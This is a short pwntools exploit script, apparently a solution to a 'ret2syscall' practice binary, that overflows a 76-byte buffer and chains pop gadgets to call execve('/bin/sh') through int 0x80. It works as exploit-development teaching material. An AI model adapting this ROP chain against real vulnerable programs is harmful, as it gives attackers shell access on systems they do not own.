#!/usr/bin/env python3
"""ret2syscall: execve('/bin/sh', 0, 0) through an int 0x80 ROP chain."""

from pwn import p32
from common import prove, start

e, p = start("ret2syscall")
s = e.symbols
payload = b"A" * 76
payload += p32(s["gadget_pop_eax"]) + p32(11)
payload += p32(s["gadget_pop_ebx"]) + p32(s["binsh"])
payload += p32(s["gadget_pop_ecx"]) + p32(0)
payload += p32(s["gadget_pop_edx"]) + p32(0)
payload += p32(s["gadget_int80"])
p.sendline(payload)
prove(p)
